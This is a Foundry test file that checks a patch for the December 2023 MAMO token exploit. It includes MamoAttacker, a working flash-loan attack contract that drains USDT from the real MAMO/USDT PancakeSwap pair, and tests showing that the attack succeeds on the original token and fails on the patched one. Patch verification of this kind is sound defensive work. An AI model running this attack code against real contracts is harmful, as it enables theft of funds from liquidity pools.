// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the MAMO (Dec 2023) exploit.
//
// The fix (patch/fix.diff): MAMO.balanceOf() adds only the vested, unclaimed part of each
// treasury bucket (Treasury.count(), what _safeTransfer() can actually settle) instead of the
// raw fund - reward. An unvested giveawayOne() credit to the PancakePair then no longer looks
// like MAMO paid into the pair. The patched runtime in patch/runtime/<address>.hex is the
// patched source (patch/src/MAMO.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code
// the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-12-MAMO_exp --match-path test/MAMO_patch.sol -vv

interface IMAMO {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function giveawayOne(address, uint256, uint8) external returns (bool);
    function setTime(address, uint256) external returns (bool);
}

IWBNB constant W_BNB = IWBNB(payable(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c));
DVM constant DODO_DVM = DVM(0xD534fAE679f7F02364D177E9D44F1D15963c0Dd7);
IMAMO constant MAMO = IMAMO(0x4341bdCEd3908A45835C67A2DbBDe2d2dAA6645D);
IERC20 constant USDT_TOKEN = IERC20(0x55d398326f99059fF775485246999027B3197955);
IPancakePair constant PAIR = IPancakePair(0x5813d7818c9d8F29A9a96B00031ef576E892DEf4); // token0 MAMO, token1 USDT
IPancakeRouter constant ROUTER = IPancakeRouter(payable(0x10ED43C718714eb63d5aA57B78B54704E256024E));
address constant BUY_TOKEN_HELPER = 0xa915Bb6D5C117fB95E9ac2edDaE68AAd5EdB5841; // whitelisted, unverified

/// The DeFiHackLabs attack from test/MAMO_exp.sol, moved into its own contract so it can run
/// against both versions. Same calls, same amounts.
contract MamoAttacker {
    function run() external {
        DODO_DVM.flashLoan(0, 19_000_000_000_000_000_000, address(this), "0x21");
    }

    function DVMFlashLoanCall(address, uint256, uint256 quoteAmount, bytes memory) public {
        W_BNB.withdraw(quoteAmount);

        (bool successBuyToken,) = BUY_TOKEN_HELPER.call{value: quoteAmount}(
            abi.encodeWithSignature("BuyToken(address)", address(PAIR))
        );
        require(successBuyToken, "BuyToken failed");

        (uint256 _amount0, uint256 _amount1,) = PAIR.getReserves();
        uint256 amount_out = ROUTER.getAmountOut(9_500_000_000_000_000_000_000_000, _amount0, _amount1);
        PAIR.swap(0, amount_out, address(this), "");

        uint256 usdtBalance = USDT_TOKEN.balanceOf(address(this));
        USDT_TOKEN.approve(address(ROUTER), usdtBalance);
        address[] memory path = new address[](2);
        path[0] = address(USDT_TOKEN);
        path[1] = address(W_BNB);
        ROUTER.swapExactTokensForTokens(usdtBalance, 0, path, address(this), block.timestamp + 60);

        W_BNB.transfer(address(DODO_DVM), 19_000_000_000_000_000_000); // payback
    }

    fallback() external payable {}
}

contract MamoPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x4341bdced3908a45835c67a2dbbde2d2daa6645d.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 34_083_189 - 1);
        vm.label(address(MAMO), "MAMO");
        vm.label(address(PAIR), "MAMO/USDT pair");
        vm.label(BUY_TOKEN_HELPER, "BuyToken helper");
    }

    function _applyPatch() internal {
        vm.etch(address(MAMO), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original token the attack drains the pair's USDT.
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairUsdtBefore = USDT_TOKEN.balanceOf(address(PAIR));
        MamoAttacker attacker = new MamoAttacker();
        attacker.run();
        uint256 pairLoss = pairUsdtBefore - USDT_TOKEN.balanceOf(address(PAIR));
        emit log_named_decimal_uint("vulnerable: pair USDT lost", pairLoss, 18);
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", W_BNB.balanceOf(address(attacker)), 18);
        assertGt(pairLoss, 5_000 ether, "pair should lose > 5,000 USDT");
        assertGt(W_BNB.balanceOf(address(attacker)), 5 ether, "attacker should profit > 5 WBNB");
    }

    /// Control: on the original token an unvested credit shows up in balanceOf but cannot be
    /// transferred -- balanceOf over-reports what the holder can spend.
    function test_vulnerable_unvestedCreditNotSpendable() public {
        address alice = makeAddr("alice");
        vm.prank(BUY_TOKEN_HELPER);
        MAMO.giveawayOne(alice, 1_000 ether, 2);
        assertEq(MAMO.balanceOf(alice), 1_000 ether, "original balanceOf counts the credit");
        vm.prank(alice);
        vm.expectRevert("Failed: Invalid balance");
        MAMO.transfer(address(0xBEEF), 1 ether);
    }

    /// Patched token: the same attack reverts at the pair's input check; nothing is drained.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint112 r0, uint112 r1,) = PAIR.getReserves();
        uint256 pairUsdtBefore = USDT_TOKEN.balanceOf(address(PAIR));
        uint256 pairMamoBefore = MAMO.balanceOf(address(PAIR));
        assertEq(pairMamoBefore, r0, "patched balanceOf(pair) equals the MAMO reserve at the fork block");

        MamoAttacker attacker = new MamoAttacker();
        vm.expectRevert("Pancake: INSUFFICIENT_INPUT_AMOUNT");
        attacker.run();

        (uint112 r0After, uint112 r1After,) = PAIR.getReserves();
        emit log_named_decimal_uint("patched: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("patched: pair USDT after", USDT_TOKEN.balanceOf(address(PAIR)), 18);
        assertEq(USDT_TOKEN.balanceOf(address(PAIR)), pairUsdtBefore, "pair keeps its USDT");
        assertEq(r0After, r0, "MAMO reserve unchanged");
        assertEq(r1After, r1, "USDT reserve unchanged");
        assertEq(W_BNB.balanceOf(address(attacker)), 0, "attacker gains no WBNB");
        assertEq(USDT_TOKEN.balanceOf(address(attacker)), 0, "attacker gains no USDT");
    }

    /// Patched token: an honest buy and sell through the MAMO/USDT pair still work.
    function test_patched_honestSwapsStillWork() public {
        _applyPatch();
        address bob = makeAddr("bob");
        deal(address(USDT_TOKEN), bob, 100 ether);

        // Buy MAMO with 100 USDT.
        (uint112 r0, uint112 r1,) = PAIR.getReserves();
        uint256 mamoOut = ROUTER.getAmountOut(100 ether, r1, r0);
        vm.startPrank(bob);
        USDT_TOKEN.transfer(address(PAIR), 100 ether);
        PAIR.swap(mamoOut, 0, bob, "");
        assertEq(MAMO.balanceOf(bob), mamoOut, "bob receives the quoted MAMO");

        // Sell it back.
        (r0, r1,) = PAIR.getReserves();
        uint256 usdtOut = ROUTER.getAmountOut(mamoOut, r0, r1);
        MAMO.transfer(address(PAIR), mamoOut);
        PAIR.swap(0, usdtOut, bob, "");
        vm.stopPrank();
        emit log_named_decimal_uint("patched: MAMO bought for 100 USDT", mamoOut, 18);
        emit log_named_decimal_uint("patched: USDT back from selling it", usdtOut, 18);
        assertEq(MAMO.balanceOf(bob), 0, "bob sold all MAMO");
        assertEq(USDT_TOKEN.balanceOf(bob), usdtOut, "bob receives the quoted USDT");
        assertGt(usdtOut, 99 ether, "round trip costs only the swap fees");
    }

    /// Patched token: treasury credits still work; balanceOf shows exactly the vested, spendable part.
    function test_patched_vestedCreditIsSpendable() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.startPrank(BUY_TOKEN_HELPER);
        MAMO.giveawayOne(alice, 1_000 ether, 2);
        assertEq(MAMO.balanceOf(alice), 0, "unvested credit is not spendable balance");
        MAMO.setTime(alice, 100);
        vm.stopPrank();

        vm.warp(block.timestamp + 50);
        assertEq(MAMO.balanceOf(alice), 500 ether, "half vested");
        vm.prank(alice);
        MAMO.transfer(address(0xBEEF), 500 ether);
        assertEq(MAMO.balanceOf(address(0xBEEF)), 500 ether, "vested part transferred");
        assertEq(MAMO.balanceOf(alice), 0, "nothing left vested yet");
        vm.prank(alice);
        vm.expectRevert("Failed: Invalid balance");
        MAMO.transfer(address(0xBEEF), 1);

        vm.warp(block.timestamp + 50);
        assertEq(MAMO.balanceOf(alice), 500 ether, "rest vested at end");
        vm.prank(alice);
        MAMO.transfer(address(0xBEEF), 500 ether);
        assertEq(MAMO.balanceOf(address(0xBEEF)), 1_000 ether, "full credit spent");
    }
}
